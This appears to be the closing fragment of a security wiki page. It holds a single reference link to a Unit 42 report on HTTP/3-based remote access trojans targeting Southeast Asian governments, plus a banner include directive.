- [19] [Unit 42 – QUIC and Covert: Novel HTTP/3-Powered RATs Target Southeast Asian Governments](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
{{#include ../../banners/hacktricks-training.md}}
